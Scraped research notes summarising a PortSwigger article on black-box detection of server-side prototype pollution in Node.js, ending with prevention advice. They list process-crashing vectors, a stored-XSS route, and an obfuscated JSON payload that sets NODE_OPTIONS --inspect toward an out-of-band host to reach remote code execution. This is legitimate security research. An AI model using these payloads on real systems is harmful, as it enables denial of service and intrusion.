---
title: "Server-side prototype pollution: Black-box detection without the DoS"
author: Gareth Heyes (PortSwigger Research)
url: https://portswigger.net/research/server-side-prototype-pollution
date_published: 2023-02-15
date_scraped: 2026-12-23
platform: portswigger
disclosed_report: none
bounty: not stated
vuln_class: prototype-pollution
---

<!-- Raw scraped text below. Source material, never copied verbatim into skills. -->

# Server-side prototype pollution: Black-box detection without the DoS (Heyes, 2023)

Definitive SSPP black-box methodology. Presented at NullCon/OWASP AppSec 2023. Companion to the Academy
server-side labs; released an open-source Burp extension (portswigger/server-side-prototype-pollution).

## Basics recap
PP occurs when a lib recursively merges objects without sanitizing keys -> attacker modifies a global
prototype (Object.prototype). `JSON.parse()` is a common cause: `{"__proto__":"x"}` parsed gives a real
own `__proto__` key. Lodash `merge(target, source)` with attacker-controlled source `__proto__` ->
pollution. Impact: config/behavior change, RCE. Famous: Bentkowski Kibana, Gerste Blitz.js (both RCE).

## The DoS problem
Server-side pollution persists for the Node process lifetime; breaking core functionality DoSes
everyone; some vectors shut down the process. Need non-destructive, toggleable probes.

## Detection methods that CAUSE DoS (do NOT use on sites you don't own)
- `encoding` -> passed to StringDecoder with invalid charset -> whole process crashes.
- modifying Object constructor (e.g. `Object.keys` -> "x") -> exceptions (content-type module).
- `expect` header -> forces 417 but can't be switched off (pollution happens after the check).
- Request body overwrite: pollute `body` + `_body` with `bodyParser.json` + `res.send(obj)` -> Express
  serves HTML content-type and reflects `_body` -> stored XSS (but always served = destructive).
  Trace where a property is read:
  `Object.defineProperty(Object.prototype,'expect',{get(){console.trace("Expect!!!");return 1337}})`

## SAFE manual probes (may need a reflected param)
- **Parameter limit** - pollute Express/qs `parameterLimit` to 1; second param becomes undefined.
- **Ignore query prefix** - pollute `ignoreQueryPrefix=true`; `?` inside a param name is ignored.
- **Allow dots** - pollute `allowDots`; dots in a param name build nested objects. Useful in a chain.
- **Content type (UTF-7)** - pollute `content-type` to `charset=utf-7`; a UTF-7 string decodes in the
  response even when the request set UTF-8 (Node `_addHeaderLine` drops the real header because the
  inherited property is already "defined").

## SAFE automated probes (in the Burp extension)
- **JSON spaces** - pollute Express `json spaces`; JSON response indentation changes. No reflection
  needed. (Patched in Express >4.17.3.)
- **Exposed headers** - needs CORS module; pollute `exposedHeaders` (array) -> reflected in
  `Access-Control-Expose-Headers` on every response.
- **Status** - pollute `status` (http-errors), obscure 400-599 code; trigger an error and see it flip
  (e.g. 510 Not Extended).
- **OPTIONS** - pollute `head` so Express router omits HEAD from the Allow methods in an OPTIONS resp.
- **JSON reflection** - (a) send keys `__proto__` and `__proto__x`; if the latter reflects but the
  former doesn't, likely PP-capable object reflection; (b) Lodash excluded-property trick - pollute a
  key, then send that key + an unrelated key as own props; only the unrelated one reflects (Lodash
  `assignMergeValue` uses `key in object`, true for the polluted prototype key).
- **Immutable prototype (generic)** - assigning a non-object to a prototype is a no-op, assigning an
  object to `Object.prototype` throws: `({}).__proto__.__proto__={}` throws; `=“x”` no-op. Difference
  in behavior reveals PP capability generically.
- **OAST** - reliable async detection + exploitation in one. Payload works across Node sinks
  (fork/exec/execSync):
```
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id\"\".oastify\"\".com"}}
```
  Double-quotes obfuscate the host on Mac/Windows/Linux to evade scrapers. If you control `--inspect`
  you get RCE via a devtools connection (no shell-command injection needed).

## Detecting JS engines / leaking code
Valid JS property names (e.g. `constructor`) reflected can leak native code (`function Object() {
[native code] }`) -> fingerprints the engine. Probe `toString/valueOf/hasOwnProperty` vs
`xtoString/...`; Rhino via `toSource/__iterator__`.

## Prevention
Use `Map`/`Set` for user-keyed lookups; `--disable-proto=delete` (defence-in-depth, bypassable via
constructor); null-prototype objects `Object.create(null)` or `{__proto__:null}`. Debug Node with
`--inspect`/`--inspect-brk` + chrome://inspect. Cites Arteau's NSEC18 paper and the Shcherbakov/
Balliu/Staicu "silent spring" arXiv paper (2207.11171) for the sink gadgets.
